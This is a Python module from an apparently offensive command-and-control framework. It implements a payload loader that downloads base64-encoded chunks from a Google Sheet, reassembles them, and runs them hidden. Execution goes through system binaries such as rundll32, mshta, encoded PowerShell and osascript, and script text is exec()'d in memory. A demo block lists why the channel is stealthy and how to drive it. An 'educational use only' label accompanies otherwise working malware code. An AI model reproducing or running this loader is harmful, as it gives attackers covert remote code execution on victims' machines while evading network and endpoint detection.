"""
Google Sheets-based Payload Loader
Downloads and executes payloads via Google Sheets (not direct URLs)

This maintains the C2 architecture where ALL communication goes through Google Sheets.
No direct IP/domain connections for C2.

EDUCATIONAL USE ONLY
"""
import os
import sys
import base64
import tempfile
import hashlib
import subprocess
from pathlib import Path
from typing import Optional, Tuple

_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

from common.config import AGENT_CREDENTIALS
from common.sheet_manager import AgentSheetManager
from agent.lolbins import WindowsLOLBins, LinuxLOLBins, MacOSLOLBins


class SheetBasedPayloadLoader:
    """
    Load and execute payloads via Google Sheets

    Architecture:
    1. C2 uploads payload chunks to agent's sheet
    2. Agent downloads chunks from sheet
    3. Agent reassembles and executes payload
    4. No direct IP/domain connections
    """

    def __init__(self, agent_sheet_id: str):
        self.agent_sheet_id = agent_sheet_id
        self.sheet_manager = AgentSheetManager(AGENT_CREDENTIALS, agent_sheet_id)
        self.temp_dir = Path(tempfile.gettempdir()) / 'aptsheet_payloads'
        self.temp_dir.mkdir(exist_ok=True)

    def download_payload_from_sheet(self, session_id: str) -> Tuple[bool, Optional[str]]:
        """
        Download payload chunks from Google Sheet

        Args:
            session_id: Unique session ID for the payload chunks

        Returns:
            (success, file_path)
        """
        try:
            print(f"[*] Downloading payload from sheet: {session_id}")

            # Get all chunks for this session from data sheet
            chunks = self.sheet_manager.get_data_chunks(session_id)

            if not chunks:
                print(f"[!] No chunks found for session: {session_id}")
                return False, None

            # Sort by chunk index
            chunks_sorted = sorted(chunks, key=lambda x: int(x.get('Chunk_Index', 0)))

            # Reconstruct payload
            payload_encoded = ''.join([chunk.get('Payload', '') for chunk in chunks_sorted])

            # Decode (base64)
            try:
                payload_bytes = base64.b64decode(payload_encoded)
            except Exception as e:
                print(f"[!] Failed to decode payload: {e}")
                return False, None

            # Get metadata from first chunk's data_type field
            # Format: "payload|filename:file.exe|hash:abc123..."
            data_type = chunks_sorted[0].get('Data_Type', '')
            filename = 'payload'
            expected_hash = ''

            if '|' in data_type:
                parts = data_type.split('|')
                for part in parts[1:]:  # Skip first part ("payload")
                    if ':' in part:
                        key, value = part.split(':', 1)
                        if key == 'filename':
                            filename = value
                        elif key == 'hash':
                            expected_hash = value

            # Verify hash
            actual_hash = hashlib.sha256(payload_bytes).hexdigest()
            if expected_hash and actual_hash != expected_hash:
                print(f"[!] Hash mismatch - payload may be corrupted")
                print(f"    Expected: {expected_hash}")
                print(f"    Actual: {actual_hash}")
                return False, None

            # Save to temp file
            temp_file = self.temp_dir / filename
            with open(temp_file, 'wb') as f:
                f.write(payload_bytes)

            # Make executable (Unix)
            if os.name != 'nt':
                os.chmod(temp_file, 0o755)

            print(f"[+] Payload downloaded: {temp_file}")
            print(f"[+] Size: {len(payload_bytes)} bytes")
            print(f"[+] SHA256: {actual_hash[:16]}...")

            return True, str(temp_file)

        except Exception as e:
            print(f"[!] Payload download failed: {e}")
            return False, None

    def execute_payload_lolbin(self, session_id: str, lolbin_method: str = 'auto') -> bool:
        """
        Download payload from sheet and execute via LOLBin

        Args:
            session_id: Session ID for payload chunks in sheet
            lolbin_method: LOLBin method to use ('auto' = platform default)

        Returns:
            Success status
        """
        # Download payload from sheet
        success, payload_path = self.download_payload_from_sheet(session_id)

        if not success or not payload_path:
            return False

        # Execute via appropriate LOLBin
        try:
            if sys.platform == 'win32':
                return self._execute_windows_lolbin(payload_path, lolbin_method)
            elif sys.platform == 'darwin':
                return self._execute_macos_lolbin(payload_path, lolbin_method)
            else:
                return self._execute_linux_lolbin(payload_path, lolbin_method)

        except Exception as e:
            print(f"[!] LOLBin execution failed: {e}")
            return False

    def _execute_windows_lolbin(self, payload_path: str, method: str) -> bool:
        """Execute on Windows via LOLBin"""
        if method == 'auto':
            # Check file type and choose appropriate method
            if payload_path.endswith('.dll'):
                method = 'rundll32'
            elif payload_path.endswith('.ps1'):
                method = 'powershell'
            else:
                # For executables, use mshta with wrapper HTA
                method = 'mshta'

        if method == 'rundll32':
            return WindowsLOLBins.exec_via_rundll32(payload_path)

        elif method == 'mshta':
            # Create HTA wrapper that executes the payload
            hta_code = f'''
            Set objShell = CreateObject("WScript.Shell")
            objShell.Run "{payload_path}", 0, False
            '''
            return WindowsLOLBins.exec_via_mshta(payload_code=hta_code)

        elif method == 'powershell':
            # Execute via PowerShell
            ps_command = f'Start-Process -FilePath "{payload_path}" -WindowStyle Hidden'
            return WindowsLOLBins.exec_via_powershell_encoded(ps_command)

        else:
            print(f"[!] Unknown Windows LOLBin method: {method}")
            return False

    def _execute_linux_lolbin(self, payload_path: str, method: str) -> bool:
        """Execute on Linux via LOLBin"""
        if method == 'auto':
            # Check if Python script
            if payload_path.endswith('.py'):
                method = 'python'
            else:
                # Direct execution
                method = 'direct'

        if method == 'direct':
            # Make executable and run
            os.chmod(payload_path, 0o755)
            subprocess.Popen(payload_path, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return True

        elif method == 'python':
            return LinuxLOLBins.exec_via_python(f'exec(open("{payload_path}").read())')

        else:
            print(f"[!] Unknown Linux LOLBin method: {method}")
            return False

    def _execute_macos_lolbin(self, payload_path: str, method: str) -> bool:
        """Execute on macOS via LOLBin"""
        if method == 'auto':
            method = 'osascript'

        if method == 'osascript':
            # Execute via osascript
            applescript = f'do shell script "{payload_path}"'
            return MacOSLOLBins.exec_via_osascript(applescript)

        elif method == 'direct':
            # Make executable and run
            os.chmod(payload_path, 0o755)
            subprocess.Popen(payload_path, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return True

        else:
            print(f"[!] Unknown macOS LOLBin method: {method}")
            return False

    def execute_script_from_sheet(self, session_id: str, script_type: str = 'python') -> bool:
        """
        Download script from sheet and execute inline

        Useful for:
        - Python scripts
        - PowerShell scripts
        - Shell scripts

        No file written to disk (memory execution)
        """
        try:
            print(f"[*] Downloading script from sheet: {session_id}")

            # Download chunks
            chunks = self.sheet_manager.get_data_chunks(session_id)

            if not chunks:
                print(f"[!] No chunks found for session: {session_id}")
                return False

            # Sort and reconstruct
            chunks_sorted = sorted(chunks, key=lambda x: int(x.get('Chunk_Index', 0)))
            script_encoded = ''.join([chunk.get('Payload', '') for chunk in chunks_sorted])

            # Decode
            script_text = base64.b64decode(script_encoded).decode('utf-8')

            print(f"[+] Script downloaded ({len(script_text)} bytes)")

            # Execute based on type
            if script_type == 'python':
                exec(script_text)
                return True

            elif script_type == 'powershell' and sys.platform == 'win32':
                # Execute PowerShell inline
                encoded_ps = base64.b64encode(script_text.encode('utf-16le')).decode()
                cmd = f'powershell.exe -NoProfile -NonInteractive -EncodedCommand {encoded_ps}'
                subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                return True

            elif script_type == 'bash' and sys.platform != 'win32':
                # Execute bash inline
                subprocess.Popen(script_text, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                return True

            else:
                print(f"[!] Unsupported script type: {script_type} on {sys.platform}")
                return False

        except Exception as e:
            print(f"[!] Script execution failed: {e}")
            return False

    def cleanup(self):
        """Clean up temporary payload files"""
        try:
            import shutil
            if self.temp_dir.exists():
                shutil.rmtree(self.temp_dir)
                print(f"[+] Cleaned up temp directory: {self.temp_dir}")
        except Exception as e:
            print(f"[!] Cleanup failed: {e}")


# Example usage
if __name__ == '__main__':
    print("=== Google Sheets-based Payload Loader ===\n")
    print("This module ensures ALL C2 communication uses Google Sheets API")
    print("No direct IP/domain connections for C2\n")

    print("📋 Workflow:")
    print("  1. C2 uploads payload chunks to agent's Google Sheet")
    print("  2. Agent downloads chunks from sheet")
    print("  3. Agent reassembles payload locally")
    print("  4. Agent executes via LOLBin (optional)")
    print()

    print("🔥 Why this is stealthy:")
    print("  ✓ All traffic is HTTPS to Google Sheets API")
    print("  ✓ Looks like legitimate Google Workspace usage")
    print("  ✓ No suspicious IP/domain connections")
    print("  ✓ Execution via signed system binaries (LOLBins)")
    print()

    print("📝 Usage:")
    print("  # C2 side - upload payload")
    print("  session_id = upload_payload_to_sheet(agent_id, payload_bytes)")
    print()
    print("  # Agent side - download and execute")
    print("  loader = SheetBasedPayloadLoader(agent_sheet_id)")
    print("  loader.execute_payload_lolbin(session_id, lolbin_method='mshta')")
    print()

    print("⚠️  EDUCATIONAL USE ONLY")
    print("   Use only in authorized testing environments")
